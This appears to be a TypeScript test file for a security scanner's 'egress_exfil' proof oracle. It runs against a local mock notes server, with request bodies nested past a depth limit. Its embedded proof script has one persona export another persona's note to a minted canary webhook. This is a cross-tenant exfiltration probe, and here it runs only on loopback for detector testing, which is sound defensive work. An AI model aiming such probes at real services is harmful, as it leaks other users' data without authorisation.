/**
 * Rung-1 loopback (< 5s): an `egress_exfil` round whose session holds a JSON request body nested past
 * `VERIFY_PAYLOAD_MAX_LEAF_DEPTH` (a block-editor document) reaches the untouched kernel over a REAL canary broker.
 * The custody snapshot must read carried tokens without projecting slots, which throws past that ceiling and aborted
 * the round in preparation: the vulnerable export confirms, the owner-checking twin rejects with no victim echo.
 */
import { liveHostRuntime } from '../src/server/core/fx/host-runtime.ts'
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { after, before, describe, it } from 'node:test'
import { CanaryBroker } from '../src/server/boundary/transport/canary-broker.ts'
import { labEgressPreambleHeaderLine } from '../src/server/boundary/transport/canary-broker-egress-capture.ts'
import type {
  HostWireAuthCustody,
  WireBindingHmac,
} from '../src/server/core/ports/kernel-host-ports.ts'
import type { RuntimeHttpRequest } from '../src/server/core/ports/kovo-scan-runtime.ts'
import type { HostFactLog } from '../src/server/host-fact-log.ts'
import '../src/server/storage/oob-relay.ts'
import { createCodingProveHost } from '../src/server/verify/coding-prove/index.ts'
import type { CodingProveHostOptions } from '../src/server/verify/coding-prove/prove-host.ts'
import {
  bindRecordedEvidence,
  createProveHostFactLog,
  createProveHostKernel,
  NO_ROLE_DENIAL_WITNESSES,
} from '../src/server/verify/coding-prove/prove-host-ports.ts'
import { bindBrokerOobCustody } from '../src/server/verify/coding-prove/oob/carrier-mint.ts'
import { PROVE_OOB_DRAIN_WINDOW } from '../src/server/verify/coding-prove/oob/custody-session.ts'
import {
  NO_SESSION_JARS,
  attestedPersonas,
  boundKernelSnapshotTestPort,
  proveHostTestPorts,
} from './helpers/prove-host-test-ports.ts'
import { OOB_DIRECT_TARGET } from '../src/server/verify/coding-prove/oob/custody-snapshot.ts'
import { VERIFY_PAYLOAD_MAX_LEAF_DEPTH } from '../src/server/run-safety-budgets.ts'
import {
  NonAuthzLeafDepthExceededError,
  scalarLeaves,
  tryParseJson,
} from '../src/server/verify/coding-prove/support/json-leaves.ts'
import { NO_REDEEMED_TOKEN_BROKER } from '../src/server/verify/coding-prove/prove-redeemed-token-custody.ts'
import { TEST_SOURCE_REPO } from './helpers/source-repo.ts'

type TargetMode = 'vulnerable' | 'owner_checked'

const PERSONAS = [
  { id: 'alice', tenant: 't-a', role: 'member', authenticated: true, routingHeaders: {} },
  { id: 'bob', tenant: 't-b', role: 'member', authenticated: true, routingHeaders: {} },
] as const
const TENANT: Readonly<Record<string, string>> = { alice: 't-a', bob: 't-b' }
const pause = (ms: number) => new Promise(resolve => setTimeout(resolve, ms))

/** Nested blocks around the seeded text: each block adds two JSON levels, so the body is far past the leaf ceiling. */
const BLOCKS = VERIFY_PAYLOAD_MAX_LEAF_DEPTH

/** b stores a deep block-editor document holding the victim canary; a exports its own note, then b's. */
const SCRIPT = `
const doc = text => { let node = { text }; for (let i = 0; i < ${BLOCKS}; i++) node = { children: [node] }; return node }
const s = await kovo.control('victimSetup', () => kovo.user('bob').fetch('/api/notes', {
  method: 'POST', json: { body: doc(kovo.mint('victimCanary')) },
}))
const own = await kovo.user('alice').fetch('/api/notes', { method: 'POST', json: { body: doc('own note') } })
const send = noteId => kovo.user('alice').fetch('/api/export', { method: 'POST', json: { noteId, webhook: kovo.mint('oobCanary') } })
const [ownId, foreignId] = [(await own.json()).id, (await s.json()).id]
await kovo.control(() => send(ownId))
await kovo.probe(() => send(foreignId))`

let broker: CanaryBroker
let target: Server
let targetOrigin = ''
let mode: TargetMode = 'vulnerable'
let runId = ''
const notes = new Map<string, { owner: string; body: string }>()

/**
 * One strictly increasing host clock for send spans, broker receipts and the watch close: a sub-millisecond loopback
 * on a raw wall clock can tie a strict kernel `before` (control end = probe send) and flake as a control-window reject.
 */
let lastHostMs = 0
const hostNow = (): number => (lastHostMs = Math.max(Date.now(), lastHostMs + 1))

before(async () => {
  broker = new CanaryBroker({ now: hostNow })
  await broker.startListener({ host: '127.0.0.1', port: 0 })
  target = createServer((req, res) => {
    let raw = ''
    req.on('data', c => (raw += c))
    req.on('end', () => {
      void (async () => {
        const persona = String(req.headers['authorization'] ?? '').replace(/^Bearer token-/, '')
        const body = JSON.parse(raw || '{}') as Record<string, unknown>
        res.setHeader('content-type', 'application/json')
        if (req.url === '/api/notes') {
          const id = `n${notes.size + 1}`
          notes.set(id, { owner: persona, body: JSON.stringify(body['body']) })
          return void res.end(JSON.stringify({ id }))
        }
        // The host asks whether the sender may read the note itself: only its owner may, in every mode.
        const read = req.method === 'GET' && notes.get(String(req.url).replace('/api/notes/', ''))
        if (read && read.owner === persona) return void res.end(JSON.stringify({ body: read.body }))
        const note = notes.get(String(body['noteId']))
        if (!note || (mode === 'owner_checked' && note.owner !== persona)) {
          res.statusCode = 403
          return void res.end('{"error":"forbidden"}')
        }
        // The lab egress sink stamps the host-HMAC'd preamble on the target's outbound callback.
        const [name = '', value = ''] = labEgressPreambleHeaderLine({
          runId,
          containerId: 'c1',
          connId: 'k1',
        })
          .trim()
          .split(': ')
        await pause(5)
        const hit = await fetch(String(body['webhook']), {
          method: 'POST',
          headers: {
            'content-type': 'application/json',
            [name]: value,
          },
          body: JSON.stringify({ exported: note.body }),
          signal: AbortSignal.timeout(2_000),
        })
        await hit.text()
        await pause(5)
        res.end('{"ok":true}')
      })().catch((err: unknown) => {
        res.statusCode = 500
        res.end(String(err))
      })
    })
  })
  await new Promise<void>(resolve => target.listen(0, '127.0.0.1', resolve))
  targetOrigin = `http://127.0.0.1:${(target.address() as AddressInfo).port}`
})

after(async () => {
  target.closeAllConnections()
  await new Promise<void>(resolve => target.close(() => resolve()))
  await broker.stopListener()
  broker.closeOob()
})

/** The broker's persona-vault custody of a hop sent as `persona` (its bearer atom, persona-bound like the real broker). */
const vaultCustodyOf = (persona: string): HostWireAuthCustody => {
  const atom = createHash('sha256').update(`atom:${persona}`).digest('hex') as WireBindingHmac
  return {
    wireCredentialAtoms: [{ carrier: 'header', name: 'authorization', valueHmac: atom }],
    setCookieTransitions: [],
    livenessAblatedAtomHmac: null,
    hostPersonaBinding: { kind: 'persona', personaHandle: persona, atomHmacs: [atom] },
  }
}

/** Loopback send recording every hop (persona bearer credential, host start / duration) into `factLog`. */
function loopbackSend(factLog: HostFactLog): CodingProveHostOptions['send'] {
  let seq = 0
  return async (persona: string, req: RuntimeHttpRequest, signal: AbortSignal) => {
    const url = new URL(req.url)
    const headers = { ...(req.headers ?? {}), authorization: `Bearer token-${persona}` }
    const startedAt = hostNow()
    const res = await fetch(url, {
      method: req.method,
      headers,
      ...(req.body !== undefined ? { body: req.body } : {}),
      signal,
    })
    const body = await res.text()
    const respHeaders = Object.fromEntries(res.headers.entries())
    const exchangeId = `${runId}:x${++seq}`
    const brokerReq = {
      origin: url.origin,
      method: req.method.toUpperCase(),
      pathAndQuery: `${url.pathname}${url.search}`,
      headers,
      ...(req.body !== undefined ? { body: req.body } : {}),
    }
    factLog.recordBrokerExchange(
      exchangeId,
      brokerReq as never,
      {
        ...brokerReq,
        status: res.status,
        reqHeaders: headers,
        respHeaders,
        body,
        bodyPreview: body,
        bodyTruncated: false,
        durationMs: hostNow() - startedAt,
      } as never,
      {
        actorTenant: TENANT[persona] ?? null,
        startedAt,
        wireAuthCustody: vaultCustodyOf(persona),
      },
    )
    return {
      status: res.status,
      headers: { ...respHeaders, 'x-kovo-exchange-id': exchangeId },
      body,
    }
  }
}

/** Whether a recorded request body really is past the ceiling the slot projection throws on. */
function leafDepthExceeded(raw: string | null | undefined): boolean {
  try {
    scalarLeaves(tryParseJson(raw ?? undefined))
    return false
  } catch (err) {
    if (err instanceof NonAuthzLeafDepthExceededError) return true
    throw err
  }
}

async function proveEgress(id: string, targetMode: TargetMode) {
  mode = targetMode
  runId = id
  notes.clear()
  const counters: string[] = []
  const judged: (readonly string[])[] = []
  const factLog = createProveHostFactLog()
  const recording = bindRecordedEvidence(factLog, loopbackSend(factLog))
  const ports = proveHostTestPorts()
  const host = createCodingProveHost({
    runHorizon: { kind: 'unbounded', reason: 'test_round_timeout_only' },
    accountStanding: { kind: 'incomplete', why: 'no_set_up_record' },
    ...{ runId, targetOrigin, personas: attestedPersonas([...PERSONAS]) },
    runtime: liveHostRuntime,
    ...{ send: recording.send, evidence: recording.evidence, kernel: createProveHostKernel() },
    ...{ endSession: NO_SESSION_JARS, getRoleDenialWitnesses: NO_ROLE_DENIAL_WITNESSES },
    forkRoleWitnesses: { kind: 'unavailable', reason: 'test_no_role_denial_ledger' },
    sessionEndingRounds: { kind: 'unavailable', reason: 'test_no_run_broker' },
    redeemedTokens: NO_REDEEMED_TOKEN_BROKER,
    oobCustody: bindBrokerOobCustody(broker, runId, targetOrigin, OOB_DIRECT_TARGET, hostNow),
    sourceRepo: TEST_SOURCE_REPO,
    declaredRoutes: { kind: 'unavailable', reason: 'test_no_declared_routes' },
    kernelSnapshots: boundKernelSnapshotTestPort({
      onDirectKernelEvaluated: ids => void judged.push(ids),
    }),
    browserPort: { kind: 'unavailable', reason: 'test_no_rendered_browser' },
    sendWebsocket: { kind: 'unavailable', reason: 'test_no_websocket_transport' },
    ...{
      originQuiesce: ports.originQuiesce,
      fsSentinels: ports.fsSentinels,
      credentialVault: ports.credentialVault,
      targetLogs: ports.targetLogs,
      dbSnapshots: ports.dbSnapshots,
      planeCaptures: ports.planeCaptures,
      statementJournal: { kind: 'unavailable', reason: 'test_no_lab_db' },
      forkUniverse: ports.forkUniverse,
    },
    onCounter: (name: string) => counters.push(name),
  })
  // A silent probe token otherwise waits out the full 15s drain window.
  using _narrowed = PROVE_OOB_DRAIN_WINDOW.narrowForTests(400)
  const outcome = await host.runProofScript({ oracle: 'egress_exfil', script: SCRIPT })
  const seedIsOverDeep = leafDepthExceeded(factLog.getExchange(`${id}:x1`)?.rawRequestBody)
  return { outcome, counters, judged, seedIsOverDeep }
}

describe('egress_exfil over a session body nested past the verify leaf-depth ceiling', () => {
  it("confirms a's export of b's deep block document in both rounds", async () => {
    const { outcome, counters, seedIsOverDeep } = await proveEgress(
      'egress-deep-vuln',
      'vulnerable',
    )
    assert.ok(seedIsOverDeep, 'the recorded session holds an over-deep request body')
    assert.equal(outcome.confirmed, true, JSON.stringify(outcome))
    assert.equal(counters.filter(c => c === 'coding_prove.egress_exfil.confirmed').length, 2)
  })

  it('an owner-checking clean twin with the same deep body reaches the kernel and rejects (0 FP)', async () => {
    const { outcome, counters, judged, seedIsOverDeep } = await proveEgress(
      'egress-deep-clean',
      'owner_checked',
    )
    assert.ok(seedIsOverDeep, 'the recorded session holds an over-deep request body')
    assert.equal(judged.length, 1, 'the kernel judged the round')
    assert.equal(outcome.confirmed, false)
    assert.equal(outcome.reasonCode, 'egress_exfil_no_victim_echo', JSON.stringify(outcome))
    assert.ok(!counters.includes('coding_prove.egress_exfil.confirmed'))
  })
})
